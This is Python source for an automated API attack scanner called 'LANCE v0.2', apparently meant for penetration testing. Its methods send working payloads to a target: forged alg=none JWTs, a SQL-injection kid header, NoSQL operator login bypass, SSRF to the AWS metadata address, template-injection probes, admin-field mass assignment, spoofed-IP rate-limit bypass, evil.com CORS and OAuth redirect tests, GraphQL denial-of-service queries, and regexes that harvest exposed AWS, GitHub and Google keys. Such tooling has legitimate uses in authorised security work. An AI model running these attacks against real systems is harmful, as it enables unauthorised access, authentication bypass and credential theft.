#!/usr/bin/env python3
"""
LANCE v0.2 — API Tester (EXCALIBUR submodule)
Full-spectrum API security testing:
REST, GraphQL, JWT, OAuth, BOLA/IDOR, injection, business logic, transport.
"""

import json
import re
import base64
import time
import random
import string
from pathlib import Path
from urllib.parse import urlparse, urljoin, urlencode, parse_qs, urlunparse
from typing import Optional

try:
    import requests
    from requests.packages.urllib3.exceptions import InsecureRequestWarning
    requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
except ImportError:
    requests = None

from auth_manager import get_auth
from rate_limiter import get_rate_limiter
from scope import in_scope

BOLD  = "\033[1m"
GREEN = "\033[92m"
YELLOW= "\033[93m"
CYAN  = "\033[96m"
RED   = "\033[91m"
RESET = "\033[0m"

def ok(msg):    print(f"  {GREEN}[+]{RESET} {msg}")
def warn(msg):  print(f"  {YELLOW}[!]{RESET} {msg}")
def vuln(msg):  print(f"  {RED}[VULN]{RESET} {BOLD}{msg}{RESET}")
def info(msg):  print(f"  {CYAN}[*]{RESET} {msg}")


class APITester:
    def __init__(self, target: str, output_dir: Path, endpoints: list[str] = None, session: str = "default"):
        self.target     = target.rstrip("/")
        self.domain     = urlparse(self.target).hostname or self.target
        self.output_dir = output_dir
        self.output_dir.mkdir(parents=True, exist_ok=True)
        self.endpoints  = endpoints or []
        self.auth       = get_auth(session)
        self.rl         = get_rate_limiter()
        self.session    = requests.Session() if requests else None
        self.findings: list[dict] = []

        if self.session:
            self.session.verify = False
            self.session.headers.update(self.rl.get_headers())
            self.session.headers.update(self.auth.get_headers())
            cookies = self.auth.get_cookie_dict()
            if cookies:
                self.session.cookies.update(cookies)

    def _req(self, method: str, url: str, **kwargs) -> Optional["requests.Response"]:
        if not in_scope(url):
            return None
        if not self.session:
            return None
        self.rl.wait()
        try:
            r = self.session.request(method, url, timeout=15, allow_redirects=True, **kwargs)
            return r
        except Exception:
            return None

    def _add_finding(self, category: str, title: str, url: str, severity: str,
                     detail: str, cvss_vector: str = "", evidence: str = ""):
        finding = {
            "category": category,
            "title": title,
            "url": url,
            "severity": severity,
            "detail": detail,
            "cvss_vector": cvss_vector,
            "evidence": evidence[:500] if evidence else "",
        }
        self.findings.append(finding)
        vuln(f"[{severity}] {title} — {url}")

    # ─── DISCOVERY ────────────────────────────────────────────────────────────

    def discover_api_specs(self) -> list[str]:
        """Auto-detect OpenAPI/Swagger/GraphQL spec endpoints."""
        info("Discovering API specification endpoints")
        spec_paths = [
            "/swagger.json", "/swagger.yaml", "/swagger/v1/swagger.json",
            "/openapi.json", "/openapi.yaml", "/openapi/v3/api-docs",
            "/api-docs", "/api-docs.json", "/api/docs",
            "/v1/api-docs", "/v2/api-docs", "/v3/api-docs",
            "/api/swagger", "/api/openapi",
            "/.well-known/openapi", "/api/schema",
            "/graphql", "/graphiql", "/playground",
            "/api/graphql", "/query",
        ]
        found_specs = []
        for path in spec_paths:
            url = self.target + path
            r = self._req("GET", url)
            if r and r.status_code in (200, 301, 302):
                found_specs.append(url)
                ok(f"API spec found: {url} [{r.status_code}]")
                if "swagger" in url or "openapi" in url or "api-docs" in url:
                    try:
                        spec_data = r.json()
                        self._parse_openapi_spec(spec_data, url)
                    except Exception:
                        pass

        out = self.output_dir / "api_specs.json"
        out.write_text(json.dumps(found_specs, indent=2))
        return found_specs

    def _parse_openapi_spec(self, spec: dict, spec_url: str):
        """Extract endpoints from OpenAPI/Swagger spec."""
        paths = spec.get("paths", {})
        base = spec.get("basePath", "") or spec.get("servers", [{}])[0].get("url", "")
        for path, methods in paths.items():
            full = self.target.rstrip("/") + "/" + path.lstrip("/")
            for method in methods.keys():
                if method.lower() in ("get","post","put","delete","patch","head","options"):
                    if full not in self.endpoints:
                        self.endpoints.append(f"{method.upper()} {full}")
        ok(f"Extracted {len(paths)} paths from OpenAPI spec at {spec_url}")

    def enumerate_api_versions(self):
        """Enumerate API versioning patterns."""
        info("Enumerating API versions")
        version_patterns = [
            "/v1/", "/v2/", "/v3/", "/v4/", "/v5/",
            "/api/v1/", "/api/v2/", "/api/v3/",
            "/api/1/", "/api/2/",
        ]
        found = []
        for v in version_patterns:
            url = self.target + v
            r = self._req("GET", url)
            if r and r.status_code not in (404,):
                found.append(url)
                ok(f"API version endpoint: {url} [{r.status_code}]")
        self.endpoints.extend(found)

    # ─── GRAPHQL ──────────────────────────────────────────────────────────────

    def test_graphql(self):
        """Full GraphQL security test suite."""
        info("Testing GraphQL endpoints")
        gql_paths = ["/graphql", "/api/graphql", "/graphiql", "/query", "/playground"]

        for path in gql_paths:
            url = self.target + path
            r = self._req("POST", url, json={"query": "{ __typename }"})
            if not r or r.status_code == 404:
                continue

            ok(f"GraphQL endpoint active: {url}")

            # Introspection
            introspection_query = {
                "query": "{ __schema { types { name fields { name type { name } } } } }"
            }
            r2 = self._req("POST", url, json=introspection_query)
            if r2 and r2.status_code == 200 and "__schema" in (r2.text or ""):
                self._add_finding(
                    "GraphQL", "GraphQL Introspection Enabled", url, "MEDIUM",
                    "Introspection exposes full schema to unauthenticated clients.",
                    "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N",
                    r2.text[:300]
                )
                # Try field suggestion abuse
                r3 = self._req("POST", url, json={"query": "{ __typ { name } }"})
                if r3 and "Did you mean" in (r3.text or ""):
                    self._add_finding(
                        "GraphQL", "GraphQL Field Suggestion Leakage", url, "LOW",
                        "Error messages suggest valid field names — schema enumeration possible without introspection.",
                        "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N",
                        r3.text[:200]
                    )

            # Batch query abuse
            batch_payload = [{"query": "{ __typename }"} for _ in range(100)]
            r4 = self._req("POST", url, json=batch_payload)
            if r4 and r4.status_code == 200 and isinstance(r4.json() if r4 else None, list):
                self._add_finding(
                    "GraphQL", "GraphQL Batch Query Abuse (DoS)", url, "MEDIUM",
                    "Server accepts batch GraphQL queries — resource exhaustion possible.",
                    "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H",
                )

            # Deep nested query (DoS)
            nested = "{ a" + "{ a" * 15 + " __typename" + "}" * 15 + "}"
            r5 = self._req("POST", url, json={"query": nested})
            if r5 and r5.elapsed.total_seconds() > 5:
                self._add_finding(
                    "GraphQL", "GraphQL Deep Query DoS", url, "MEDIUM",
                    "Deeply nested queries cause server-side delays — no query depth limit.",
                    "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H",
                )

    # ─── JWT ATTACKS ──────────────────────────────────────────────────────────

    def test_jwt(self):
        """JWT algorithm confusion, none alg, weak secret, expired acceptance."""
        token = self.auth.data.get("bearer_token")
        if not token:
            info("No JWT token in auth session — skipping JWT tests")
            return

        info(f"Testing JWT: {token[:40]}...")
        parts = token.split(".")
        if len(parts) != 3:
            return

        # Decode header and payload
        def b64pad(s): return s + "=" * (-len(s) % 4)
        try:
            header  = json.loads(base64.urlsafe_b64decode(b64pad(parts[0])))
            payload = json.loads(base64.urlsafe_b64decode(b64pad(parts[1])))
        except Exception:
            return

        original_alg = header.get("alg", "")
        info(f"JWT algorithm: {original_alg} | Claims: {list(payload.keys())}")

        # 1. None algorithm attack
        none_header = base64.urlsafe_b64encode(
            json.dumps({"alg": "none", "typ": "JWT"}).encode()
        ).rstrip(b"=").decode()
        none_payload = parts[1]
        none_token = f"{none_header}.{none_payload}."

        for endpoint in self.endpoints[:10]:
            url = endpoint.split(" ")[-1] if " " in endpoint else endpoint
            if not url.startswith("http"):
                continue
            r = self._req("GET", url, headers={"Authorization": f"Bearer {none_token}"})
            if r and r.status_code not in (401, 403):
                self._add_finding(
                    "JWT", "JWT None Algorithm Accepted", url, "CRITICAL",
                    "Server accepts JWT with alg=none — signature not verified.",
                    "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H",
                    f"Status: {r.status_code}"
                )
                break

        # 2. Algorithm confusion RS256 → HS256 (if original is RS256)
        if "RS" in original_alg or "ES" in original_alg:
            warn(f"JWT uses {original_alg} — RS256→HS256 confusion attack applicable (manual step required: need public key)")

        # 3. Check expiry enforcement
        if "exp" in payload:
            exp = payload["exp"]
            now = int(time.time())
            if exp < now:
                info("JWT is expired — testing if server still accepts it")
                for endpoint in self.endpoints[:5]:
                    url = endpoint.split(" ")[-1] if " " in endpoint else endpoint
                    if not url.startswith("http"):
                        continue
                    r = self._req("GET", url, headers={"Authorization": f"Bearer {token}"})
                    if r and r.status_code not in (401, 403):
                        self._add_finding(
                            "JWT", "Expired JWT Accepted", url, "HIGH",
                            "Server accepts expired JWT tokens — no expiry validation.",
                            "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N",
                        )
                        break

        # 4. kid header injection
        kid_header = {**header, "kid": "' UNION SELECT 'aaa' --"}
        kid_header_enc = base64.urlsafe_b64encode(json.dumps(kid_header).encode()).rstrip(b"=").decode()
        kid_token = f"{kid_header_enc}.{parts[1]}.{parts[2]}"
        for endpoint in self.endpoints[:5]:
            url = endpoint.split(" ")[-1] if " " in endpoint else endpoint
            if not url.startswith("http"):
                continue
            r = self._req("GET", url, headers={"Authorization": f"Bearer {kid_token}"})
            if r and r.status_code == 500:
                self._add_finding(
                    "JWT", "JWT kid Header SQLi", url, "CRITICAL",
                    "Server errors on SQLi in JWT kid header — possible SQL injection in key lookup.",
                    "CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:C/C:H/I:H/A:H",
                )

    # ─── OAUTH TESTING ────────────────────────────────────────────────────────

    def test_oauth(self):
        """OAuth 2.0 misconfiguration checks."""
        info("Testing OAuth 2.0 configurations")
        oauth_paths = [
            "/oauth/authorize", "/oauth2/authorize", "/auth/oauth",
            "/.well-known/oauth-authorization-server",
            "/.well-known/openid-configuration",
        ]

        for path in oauth_paths:
            url = self.target + path
            r = self._req("GET", url)
            if not r or r.status_code == 404:
                continue
            ok(f"OAuth endpoint: {url} [{r.status_code}]")

            # Open redirect_uri
            evil_redirect = "https://evil.com/callback"
            test_url = f"{url}?response_type=code&client_id=test&redirect_uri={evil_redirect}&scope=openid"
            r2 = self._req("GET", test_url, allow_redirects=False)
            if r2 and r2.status_code in (301, 302):
                loc = r2.headers.get("Location", "")
                if "evil.com" in loc:
                    self._add_finding(
                        "OAuth", "Open Redirect on redirect_uri", url, "HIGH",
                        "OAuth authorization endpoint redirects to attacker-controlled URI.",
                        "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:L/A:N",
                        f"Location: {loc}"
                    )

            # State parameter missing
            test_url2 = f"{url}?response_type=code&client_id=test&redirect_uri={self.target}/callback"
            r3 = self._req("GET", test_url2, allow_redirects=False)
            if r3 and r3.status_code in (200, 301, 302):
                if "state" not in (r3.headers.get("Location", "") + r3.text):
                    self._add_finding(
                        "OAuth", "Missing OAuth State Parameter (CSRF)", url, "MEDIUM",
                        "OAuth flow does not enforce state parameter — CSRF attack possible.",
                        "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:L/A:N",
                    )

    # ─── BOLA / IDOR ──────────────────────────────────────────────────────────

    def test_bola_idor(self):
        """BOLA / IDOR enumeration on discovered endpoints."""
        info("Testing BOLA / IDOR on endpoints")

        id_patterns = [
            re.compile(r"/(\d+)"),
            re.compile(r"/([a-f0-9]{8}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{12})"),  # UUID
            re.compile(r"/([a-f0-9]{24})"),  # MongoDB ObjectId
        ]

        tested = 0
        for raw_ep in self.endpoints[:100]:
            url = raw_ep.split(" ")[-1] if " " in raw_ep else raw_ep
            if not url.startswith("http"):
                continue
            if not in_scope(url):
                continue

            for pattern in id_patterns:
                match = pattern.search(url)
                if not match:
                    continue

                original_id = match.group(1)
                # Try adjacent IDs or a null UUID
                if original_id.isdigit():
                    test_ids = [str(int(original_id) + 1), str(int(original_id) - 1), "0", "1"]
                elif "-" in original_id:
                    test_ids = ["00000000-0000-0000-0000-000000000001"]
                else:
                    test_ids = ["000000000000000000000001"]

                r_orig = self._req("GET", url)
                if not r_orig or r_orig.status_code in (401, 403, 404):
                    continue

                for tid in test_ids:
                    test_url = url.replace(original_id, tid)
                    r_test = self._req("GET", test_url)
                    if r_test and r_test.status_code == 200 and len(r_test.text) > 50:
                        self._add_finding(
                            "BOLA/IDOR", "Broken Object Level Authorization (BOLA/IDOR)",
                            test_url, "HIGH",
                            f"Object {tid} accessible — may belong to another user. Original ID: {original_id}",
                            "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:L/A:N",
                            f"Status: {r_test.status_code} | Body preview: {r_test.text[:200]}"
                        )
                        break
                tested += 1
                if tested > 50:
                    break

        ok(f"BOLA/IDOR test complete: {tested} endpoints tested")

    # ─── BROKEN FUNCTION LEVEL AUTHORIZATION ─────────────────────────────────

    def test_bfla(self):
        """Test function-level authorization — privilege escalation via role swap."""
        info("Testing Broken Function Level Authorization (BFLA)")
        admin_patterns = ["/admin", "/api/admin", "/management", "/internal", "/superuser", "/staff", "/dashboard/admin"]

        for path in admin_patterns:
            url = self.target + path
            r = self._req("GET", url)
            if r and r.status_code not in (401, 403, 404):
                self._add_finding(
                    "BFLA", "Admin Endpoint Accessible Without Authorization",
                    url, "CRITICAL",
                    f"Admin/privileged endpoint returned {r.status_code} — function-level auth missing.",
                    "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H",
                    f"Status: {r.status_code}"
                )

    # ─── MASS ASSIGNMENT ─────────────────────────────────────────────────────

    def test_mass_assignment(self):
        """Test mass assignment on POST/PUT endpoints."""
        info("Testing mass assignment")
        privileged_fields = ["is_admin", "role", "admin", "isAdmin", "is_superuser",
                             "permissions", "group", "account_type", "level", "privilege"]

        for raw_ep in self.endpoints[:50]:
            parts = raw_ep.split(" ", 1)
            method = parts[0] if len(parts) == 2 else "GET"
            url = parts[1] if len(parts) == 2 else parts[0]

            if method not in ("POST", "PUT", "PATCH"):
                continue
            if not url.startswith("http"):
                continue

            payload = {f: True for f in privileged_fields}
            payload["is_admin"] = True
            payload["role"] = "admin"

            r = self._req(method, url, json=payload)
            if r and r.status_code in (200, 201):
                resp_text = r.text.lower()
                for field in privileged_fields:
                    if field in resp_text:
                        self._add_finding(
                            "Mass Assignment", "Possible Mass Assignment Vulnerability",
                            url, "HIGH",
                            f"Privileged field '{field}' reflected in response after injection in {method} body.",
                            "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N",
                            r.text[:300]
                        )
                        break

    # ─── HTTP VERB TAMPERING ──────────────────────────────────────────────────

    def test_verb_tampering(self):
        """Test HTTP verb tampering across discovered endpoints."""
        info("Testing HTTP verb tampering")
        verbs = ["GET", "POST", "PUT", "DELETE", "PATCH", "HEAD", "OPTIONS", "TRACE", "CONNECT"]

        for raw_ep in self.endpoints[:30]:
            url = raw_ep.split(" ")[-1] if " " in raw_ep else raw_ep
            if not url.startswith("http"):
                continue

            base_r = self._req("GET", url)
            if not base_r:
                continue

            for verb in ["DELETE", "PUT", "PATCH"]:
                r = self._req(verb, url, json={})
                if r and r.status_code not in (404, 405, 501) and base_r.status_code == 403:
                    self._add_finding(
                        "Verb Tampering", f"HTTP Verb Tampering — {verb} Bypasses Access Control",
                        url, "HIGH",
                        f"GET → 403, {verb} → {r.status_code}. Verb tampering may bypass authorization.",
                        "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N",
                    )

    # ─── PARAMETER POLLUTION ─────────────────────────────────────────────────

    def test_hpp(self):
        """HTTP Parameter Pollution."""
        info("Testing HTTP Parameter Pollution (HPP)")
        for raw_ep in self.endpoints[:20]:
            url = raw_ep.split(" ")[-1] if " " in raw_ep else raw_ep
            if not url.startswith("http") or "?" not in url:
                continue

            parsed = urlparse(url)
            params  = parse_qs(parsed.query)
            if not params:
                continue

            first_key = list(params.keys())[0]
            dup_url   = url + f"&{first_key}=HPP_TEST"
            r = self._req("GET", dup_url)
            if r and r.status_code == 200 and "HPP_TEST" in r.text:
                self._add_finding(
                    "Injection", "HTTP Parameter Pollution (HPP)",
                    url, "MEDIUM",
                    f"Duplicate parameter '{first_key}' reflected — HPP may affect business logic.",
                    "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:N",
                )

    # ─── CONTENT TYPE CONFUSION ───────────────────────────────────────────────

    def test_content_type_confusion(self):
        """Test content-type confusion attacks."""
        info("Testing content-type confusion")
        content_types = [
            "text/xml",
            "application/xml",
            "multipart/form-data",
            "text/plain",
            "application/x-www-form-urlencoded",
        ]
        for raw_ep in self.endpoints[:20]:
            parts = raw_ep.split(" ", 1)
            method = parts[0] if len(parts) == 2 and parts[0] in ("POST","PUT","PATCH") else "POST"
            url    = parts[1] if len(parts) == 2 else parts[0]
            if not url.startswith("http"):
                continue

            baseline = self._req(method, url, json={"test": "value"})
            if not baseline:
                continue

            for ct in content_types:
                r = self._req(method, url,
                              data='{"test":"value"}',
                              headers={"Content-Type": ct})
                if r and r.status_code == 200 and baseline.status_code in (400, 415):
                    self._add_finding(
                        "Injection", f"Content-Type Confusion ({ct})",
                        url, "LOW",
                        f"Server accepts {ct} despite expecting JSON — type confusion possible.",
                        "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:N",
                    )

    # ─── NOSQL INJECTION ──────────────────────────────────────────────────────

    def test_nosql_injection(self):
        """NoSQL injection in JSON body and query params."""
        info("Testing NoSQL injection")
        nosql_payloads = [
            {"$gt": ""},
            {"$ne": None},
            {"$where": "1==1"},
            {"$regex": ".*"},
            {"$exists": True},
        ]

        for raw_ep in self.endpoints[:20]:
            parts = raw_ep.split(" ", 1)
            method = parts[0] if len(parts) == 2 else "POST"
            url    = parts[1] if len(parts) == 2 else parts[0]
            if not url.startswith("http") or method not in ("POST","PUT","PATCH"):
                continue

            for payload_val in nosql_payloads:
                body = {"username": payload_val, "password": payload_val}
                r = self._req(method, url, json=body)
                if r and r.status_code == 200 and len(r.text) > 100:
                    self._add_finding(
                        "Injection", "NoSQL Injection",
                        url, "CRITICAL",
                        f"NoSQL operator {list(payload_val.keys())[0]} returned 200 with data — possible auth bypass.",
                        "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:N",
                        r.text[:300]
                    )
                    break

    # ─── SSRF ─────────────────────────────────────────────────────────────────

    def test_ssrf(self):
        """SSRF via URL-accepting parameters."""
        info("Testing SSRF")
        ssrf_params = ["url", "redirect", "next", "return", "callback", "image",
                       "img", "src", "href", "path", "file", "fetch", "load", "proxy"]
        canary = "http://169.254.169.254/latest/meta-data/"  # AWS IMDS

        for raw_ep in self.endpoints[:30]:
            url = raw_ep.split(" ")[-1] if " " in raw_ep else raw_ep
            if not url.startswith("http"):
                continue

            for param in ssrf_params:
                test_url = f"{url}{'&' if '?' in url else '?'}{param}={canary}"
                r = self._req("GET", test_url)
                if r and r.status_code == 200 and ("ami-id" in r.text or "instance-id" in r.text or "169.254" in r.text):
                    self._add_finding(
                        "Injection", "Server-Side Request Forgery (SSRF) — AWS IMDS",
                        test_url, "CRITICAL",
                        f"Parameter '{param}' fetched AWS IMDS endpoint — full SSRF confirmed.",
                        "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H",
                        r.text[:300]
                    )

    # ─── CORS MISCONFIGURATION ────────────────────────────────────────────────

    def test_cors(self):
        """CORS misconfiguration checks."""
        info("Testing CORS misconfiguration")
        origins_to_test = [
            "https://evil.com",
            "null",
            f"https://attacker.{self.domain}",
            f"https://{self.domain}.evil.com",
        ]

        for raw_ep in self.endpoints[:10]:
            url = raw_ep.split(" ")[-1] if " " in raw_ep else raw_ep
            if not url.startswith("http"):
                continue

            for origin in origins_to_test:
                r = self._req("GET", url, headers={"Origin": origin})
                if not r:
                    continue
                acao = r.headers.get("Access-Control-Allow-Origin", "")
                acac = r.headers.get("Access-Control-Allow-Credentials", "")

                if acao == "*" and acac.lower() == "true":
                    self._add_finding(
                        "CORS", "CORS Wildcard with Credentials",
                        url, "HIGH",
                        "CORS allows * with credentials=true — browsers will reject but misconfiguration is dangerous.",
                        "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:N",
                    )
                elif acao == origin and acac.lower() == "true":
                    self._add_finding(
                        "CORS", f"CORS Reflected Origin with Credentials — {origin}",
                        url, "HIGH",
                        f"Server reflects Origin header ({origin}) with credentials=true — full cross-origin data theft possible.",
                        "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:N",
                        f"ACAO: {acao} | ACAC: {acac}"
                    )
                elif origin == "null" and acao == "null":
                    self._add_finding(
                        "CORS", "CORS Null Origin Accepted",
                        url, "MEDIUM",
                        "Server accepts null Origin — sandbox iframe requests bypass SOP.",
                        "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:L/A:N",
                    )

    # ─── SECURITY HEADERS ─────────────────────────────────────────────────────

    def test_security_headers(self):
        """Audit security response headers."""
        info("Auditing security headers")
        r = self._req("GET", self.target)
        if not r:
            return

        checks = {
            "X-Content-Type-Options": "nosniff",
            "X-Frame-Options": None,
            "Strict-Transport-Security": None,
            "Content-Security-Policy": None,
            "X-XSS-Protection": None,
            "Referrer-Policy": None,
            "Permissions-Policy": None,
        }

        for header, expected in checks.items():
            val = r.headers.get(header, "")
            if not val:
                self._add_finding(
                    "Headers", f"Missing Security Header: {header}",
                    self.target, "LOW",
                    f"Response missing {header} header.",
                    "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:L/I:L/A:N",
                )
            elif expected and val != expected:
                self._add_finding(
                    "Headers", f"Misconfigured Security Header: {header}",
                    self.target, "INFO",
                    f"{header}: {val} (expected: {expected})",
                )

    # ─── RATE LIMIT BYPASS ────────────────────────────────────────────────────

    def test_rate_limit_bypass(self):
        """Test rate limit bypass via header manipulation."""
        info("Testing rate limit bypass")
        bypass_headers = [
            ("X-Forwarded-For", "1.2.3.4"),
            ("X-Real-IP", "5.6.7.8"),
            ("X-Originating-IP", "9.10.11.12"),
            ("X-Remote-IP", "13.14.15.16"),
            ("True-Client-IP", "17.18.19.20"),
        ]

        test_url = self.target + "/api/login" if "/api/login" in self.endpoints else self.target

        # First: hit endpoint rapidly to detect rate limit
        codes = []
        for _ in range(10):
            r = self._req("POST", test_url, json={"username": "test", "password": "test"})
            if r:
                codes.append(r.status_code)

        if 429 not in codes:
            info("No rate limiting detected on rapid requests")
            return

        ok("Rate limiting detected — testing bypass headers")
        for h_name, h_val in bypass_headers:
            r = self._req("POST", test_url,
                          json={"username": "test", "password": "bypass_test"},
                          headers={h_name: h_val})
            if r and r.status_code != 429:
                self._add_finding(
                    "Rate Limiting", f"Rate Limit Bypass via {h_name}",
                    test_url, "MEDIUM",
                    f"Adding {h_name}: {h_val} bypasses rate limiting (got {r.status_code} instead of 429).",
                    "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:L",
                )

    # ─── SSTI ─────────────────────────────────────────────────────────────────

    def test_ssti(self):
        """Server-Side Template Injection."""
        info("Testing SSTI")
        ssti_payloads = {
            "{{7*7}}": "49",
            "${7*7}": "49",
            "<%= 7*7 %>": "49",
            "#{7*7}": "49",
            "{{7*'7'}}": "7777777",
        }

        for raw_ep in self.endpoints[:20]:
            url = raw_ep.split(" ")[-1] if " " in raw_ep else raw_ep
            if not url.startswith("http") or "?" not in url:
                continue

            for payload, expected in ssti_payloads.items():
                parsed = urlparse(url)
                params = parse_qs(parsed.query)
                if not params:
                    continue
                first_key = list(params.keys())[0]
                test_url = url.replace(f"{first_key}={params[first_key][0]}", f"{first_key}={payload}")
                r = self._req("GET", test_url)
                if r and expected in r.text:
                    self._add_finding(
                        "Injection", "Server-Side Template Injection (SSTI)",
                        test_url, "CRITICAL",
                        f"Template expression {payload} evaluated to {expected} — RCE likely.",
                        "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H",
                        r.text[:300]
                    )

    # ─── API KEY EXPOSURE ─────────────────────────────────────────────────────

    def test_api_key_exposure(self):
        """Check for API key exposure in JS files and responses."""
        info("Testing API key exposure in JS/responses")
        api_key_patterns = [
            re.compile(r'(?:api[_-]?key|apikey|api[_-]?secret)\s*[=:]\s*["\']([A-Za-z0-9\-_]{20,})["\']', re.I),
            re.compile(r'(?:bearer|token)\s*[=:]\s*["\']([A-Za-z0-9\-_.]{30,})["\']', re.I),
            re.compile(r'sk-[A-Za-z0-9]{32,}'),  # OpenAI style
            re.compile(r'AIza[0-9A-Za-z\-_]{35}'),  # Google API key
            re.compile(r'AKIA[0-9A-Z]{16}'),  # AWS key
            re.compile(r'ghp_[A-Za-z0-9]{36}'),  # GitHub PAT
        ]

        js_endpoints = [ep for ep in self.endpoints if ".js" in ep.split("?")[0]][:20]
        for url in js_endpoints:
            if not url.startswith("http"):
                continue
            r = self._req("GET", url)
            if not r:
                continue
            for pattern in api_key_patterns:
                matches = pattern.findall(r.text)
                for match in matches:
                    self._add_finding(
                        "Exposure", "API Key / Secret Exposed in JS",
                        url, "CRITICAL",
                        f"Potential key/secret found matching pattern: {match[:20]}...",
                        "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:N",
                        f"Pattern: {pattern.pattern[:50]}"
                    )

    # ─── FULL RUN ─────────────────────────────────────────────────────────────

    def run_all(self) -> list[dict]:
        print(f"\n{BOLD}{CYAN}{'='*60}{RESET}")
        print(f"{BOLD}{CYAN}  API TESTER — {self.target}{RESET}")
        print(f"{BOLD}{CYAN}{'='*60}{RESET}")

        self.discover_api_specs()
        self.enumerate_api_versions()
        self.test_graphql()
        self.test_jwt()
        self.test_oauth()
        self.test_bola_idor()
        self.test_bfla()
        self.test_mass_assignment()
        self.test_verb_tampering()
        self.test_hpp()
        self.test_content_type_confusion()
        self.test_nosql_injection()
        self.test_ssrf()
        self.test_cors()
        self.test_security_headers()
        self.test_rate_limit_bypass()
        self.test_ssti()
        self.test_api_key_exposure()

        out = self.output_dir / "api_report.json"
        out.write_text(json.dumps(self.findings, indent=2))
        ok(f"API testing complete — {len(self.findings)} findings → {out}")
        return self.findings
